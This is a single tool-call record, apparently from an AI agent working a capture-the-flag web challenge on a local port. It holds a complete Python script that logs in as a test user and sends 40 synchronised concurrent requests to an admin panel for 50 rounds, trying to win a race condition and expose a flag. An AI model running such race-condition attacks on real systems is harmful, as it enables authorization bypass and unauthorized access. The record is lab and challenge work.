# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"高并发 40 连接同刻饱和 + 精确 0 延迟 admin GET 竞态, 50 轮","directly_call_tool_name":"bash","directly_call_tool_params":{"command":"cat \u003e /tmp/t3.py \u003c\u003c'EOF'\nimport socket, threading, re\n\ndef recv_all(s, wait=1.0):\n    s.settimeout(wait)\n    data = b\"\"\n    try:\n        while True:\n            d = s.recv(65536)\n            if not d: break\n            data += d\n    except socket.timeout: pass\n    return data\n\ndef login():\n    body = \"username=test\u0026password=test\"\n    s = socket.create_connection((\"127.0.0.1\",32881), timeout=5)\n    s.sendall(f\"POST /login HTTP/1.1\\r\\nHost: 127.0.0.1:32881\\r\\nContent-Type: application/x-www-form-urlencoded\\r\\nContent-Length: {len(body)}\\r\\n\\r\\n{body}\".encode())\n    d = recv_all(s)\n    s.close()\n    m = re.search(rb\"Set-Cookie: session=([^;\\r\\n]+)\", d)\n    return m.group(1).decode() if m else None\n\ndef admin_probe(ck):\n    s = socket.create_connection((\"127.0.0.1\",32881), timeout=5)\n    s.sendall(f\"GET /admin_panel HTTP/1.1\\r\\nHost: 127.0.0.1:32881\\r\\nCookie: session={ck}\\r\\n\\r\\n\".encode())\n    d = recv_all(s, 0.8)\n    s.close()\n    body = d.split(b\"\\r\\n\\r\\n\",1)[-1]\n    return len(body), b\"errorModal\" in body, b\"flag{\" in body.lower()\n\nhits = 0\nfor rnd in range(50):\n    ck = login()\n    if not ck: continue\n    res = []\n    lock = threading.Lock()\n    barrier = threading.Barrier(40)\n    def hit(i):\n        barrier.wait()\n        r = admin_probe(ck)\n        with lock: res.append(r)\n    ts = [threading.Thread(target=hit, args=(i,)) for i in range(40)]\n    for t in ts: t.start()\n    for t in ts: t.join(5)\n    ok = [r for r in res if not r[1] and r[0] \u003e 4000]\n    flags = [r for r in res if r[2]]\n    if ok or flags:\n        print(f\"round {rnd}: HIT ok={len(ok)} flags={len(flags)}\")\n        hits += 1\n        if flags: break\nprint(\"hits:\", hits, \"/50\")\nEOF\npython3 /tmp/t3.py","timeout":180},"identifier":"heavy_race_50rounds"}
```

